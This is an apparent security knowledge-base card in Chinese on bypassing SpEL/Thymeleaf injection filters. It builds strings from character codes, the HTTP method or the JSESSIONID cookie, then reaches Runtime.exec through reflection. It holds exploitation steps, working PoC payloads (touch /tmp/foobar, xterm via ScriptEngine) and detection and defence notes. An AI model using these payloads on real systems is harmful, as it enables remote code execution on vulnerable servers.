---
id: web-java-expression-spel-request-builtin-noquote-string-construction
title: SpEL 无引号字符构造与 request 内置对象反射执行
type: scenario
domain: web
path: web/java/expression/spel
technique: spel-runtime-string-construction-request-builtin-bypass
tags:
- java
- spring
- spel
- ssti
- waf-bypass
- reflection
- thymeleaf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V939
  verified_at: '2026-11-18T00:39:23+08:00'
  notes: 已对照原文与13张图片核对：T(String).getName()[0].replace、Character.toString、HTTP 方法首字符与 JSESSIONID 外部字符串构造、request/#this 反射执行均与原文一致；原文 PoC 的 touch/tmp/foobar 为缺空格笔误，卡中规范为 touch /tmp/foobar。已修正一句话结论中'全程不出现引号'的过度表述（反射载荷仍可含引号）。未验证点：getName()[0].replace 语义依赖具体 SpEL/Thymeleaf 环境，未实机复现。
url: /docs/web/java/expression/spel/web-java-expression-spel-request-builtin-noquote-string-construction/
draft: false
kb_aliases:
- SpEL 无引号绕过
- SpEL 字符构造字符串
- SpEL request 内置对象利用
- getName 索引构造字符
---

## 一句话结论

当 SpEL 注入点过滤引号/危险关键字、但求值上下文暴露了 `request`/`this` 等对象时，可在表达式内用字符代码运算（`T(String).getName()[0].replace(...)`、`T(Character).toString(n)`）或请求自身的数据（HTTP 方法首字符、`JSESSIONID`）在运行时拼出任意字符串，再经 `getClass().getClassLoader().loadClass(...).getMethod(...).invoke(...)` 反射完成命令执行；执行侧不依赖 `T(执行类)` 与 `new`，敏感字符串可按需逐字符构造，避免在请求中留下明文。

## 原理

- SpEL 的字符串字面量会被引号黑名单拦截，但表达式求值发生在服务端，字符串可以在求值期由字符码构造；WAF 看到的请求体里没有 `Runtime`、`exec` 等明文。
- `T(String).getName()` 返回 `java.lang.String`，`[0]` 取出首字符 `j`（字符码 106）；对字符调用 `replace(106,104)` 得到 `h`，类似地把 106 分别替换成 51/122/104/49 可拼出 `h3zh1`。整个字符串由固定类名派生，不依赖请求中的可控输入。
- `T(Character).toString(104)` 直接把整数按字符码转成单字符字符串，再用 `+` 拼接。
- 更隐蔽的方式是把字符串来源放在请求本身：`#request.getMethod()` 返回 `POST`/`GET`，`substring(0,1)` 取首字符 `P`(80) 或 `G`(71)，`replace(80,104)` 变成 `h`；`#request.getRequestedSessionId()` 直接返回客户端 Cookie 中的 `JSESSIONID` 值，攻击者把任意字符串放进该 Cookie 即可在表达式中读取，完全绕开请求参数的字符过滤。
- 执行侧不需要 `T(SomeClass)` 与 `new`：`request.getClass()`（或 `#this.getClass()`）拿到 `Class`，再 `getClassLoader().loadClass("java.lang.Runtime").getMethod("getRuntime").invoke(null).exec(...)`。反射 API（`getClass`、`getClassLoader`、`loadClass`、`getMethod`、`invoke`）通常不在关键字黑名单里。
- 若目标缺省环境为 Thymeleaf/Spring MVC，`#request`/`request` 常被注册进表达式上下文；`#this` 指向当前求值对象，同样可取得 Class。前提是求值上下文为 `StandardEvaluationContext` 一类允许方法调用的实现。
- 该技巧之所以成立：过滤发生在字符串层面，而 SpEL 具备图灵完备的表达式能力，可在求值期重新构造被过滤的敏感标识符；安全边界应放在 AST/上下文能力上，而不是字面量匹配。

## 触发条件

- 存在 SpEL 注入点，且求值上下文为默认/`StandardEvaluationContext`（允许方法调用、反射与属性访问）。
- WAF 或业务过滤器按引号、`Runtime`、`exec`、`ProcessBuilder` 等字面量做静态拦截。
- 表达式上下文暴露了 `request`、`#request`、`#this` 等对象之一（Thymeleaf/Spring MVC 集成常见）。
- 目标 JDK 的 `Character.toString`、`String.replace` 等基础 API 可用（Java 8+ 均满足）。

## 利用步骤

1. 先确认表达式执行与过滤粒度：提交 `1+1`、`T(java.lang.Math).PI`；再提交带引号的字符串观察是否被拦截。
2. 若引号被拦，用 `T(String).getName()[0].replace(...)` 或 `T(Character).toString(n)` 构造探测字符串（如 `id`、`whoami`、类名片段）。
3. 若请求参数被过滤，改用 `#request.getMethod().substring(0,1).replace(...)` 从 HTTP 方法取字符，或用 `JSESSIONID` Cookie 携带任意字符串并通过 `#request.getRequestedSessionId()` 读取。
4. 用 `request.getClass().getClassLoader().loadClass(...)` 或 `#this.getClass().forName(...)` 获取目标类，`getMethod(...).invoke(...)` 调用静态方法，避开 `T()` 与 `new`。
5. 组合 `Runtime.getRuntime().exec(...)` 或 ScriptEngine `eval` 执行命令，必要时把命令字符串也用同样方法拼出。

## PoC

```text
# 用 String 类名首字符做字符码替换，拼出 h3zh1
[[${T(String).getName()[0].replace(106,104)+T(String).getName()[0].replace(106,51)+T(String).getName()[0].replace(106,122)+T(String).getName()[0].replace(106,104)+T(String).getName()[0].replace(106,49)}]]

# Character.toString 逐字符构造
[[${T(Character).toString(104)+T(Character).toString(51)+T(Character).toString(122)+T(Character).toString(104)+T(Character).toString(49)}]]

# 用 HTTP 方法首字符构造（POST 的 P=80 替换为 h=104）
#request.getMethod().substring(0,1).replace(80,104)%2b#request.getMethod().substring(0,1).replace(80,51)%2b#request.getMethod().substring(0,1).replace(80,122)%2b#request.getMethod().substring(0,1).replace(80,104)%2b#request.getMethod().substring(0,1).replace(80,49)

# Cookie 携带外部字符串并读回
Cookie: JSESSIONID=h3zh1;
content=[[${#request.getRequestedSessionId()}]]

# 无 T()/new 的反射执行
request.getClass().getClassLoader().loadClass("java.lang.Runtime").getMethod("getRuntime").invoke(null).exec("touch /tmp/foobar")
#this.getClass().forName("javax.script.ScriptEngineManager").newInstance().getEngineByName("js").eval("java.lang.Runtime.getRuntime().exec('xterm')")
```

## 变体与关联

- 变体：字符码来源可换成 `T(String).getName()` 的任意下标、`T(Character)`、`request.getMethod()`、`request.getRequestedSessionId()`，以及任何上下文中的既有字符串属性。
- 变体：反射执行可换成 ScriptEngine `eval`、`URLClassLoader` 远程加载 jar、`ClassLoader.getSystemClassLoader().loadClass(...)`，或经 Spring 类（如 `org.springframework.expression.Expression`）取 AppClassLoader。
- 关联：[[web-java-expression-spel-waf-bypass-scriptengine-reflection]]（关键字/引号过滤下的字符数组、Base64、ScriptEngine 绕过）；[[web-java-expression-spel-restricted-reflection-memshell]]（T()/new 被 AST 限制时的反射链）；[[web-java-expression-spel-injection-to-rce]]（基础注入与执行）。
- 依赖：`request`/`#request` 暴露程度随框架与版本不同；`getEngineByName('js')` 依赖 Nashorn（JDK 8）或额外脚本引擎，需先验证。

## 检测与防御

- 检测：表达式参数中出现 `getName()[0].replace(`、`Character.toString(`、`getRequestedSessionId`、`getClassLoader`、`loadClass`、`getMethod(`、`invoke(` 等组合；同一参数反复出现探测性表达式；响应中出现计算后的字符串或命令输出。
- 防御：改用 `SimpleEvaluationContext` 并禁用类型引用、方法调用、构造器；不要把 `request`/`#request` 等对象暴露给表达式；对表达式做 AST 级白名单；`JSESSIONID` 应是随机不可控值，不应被业务当作数据来源。
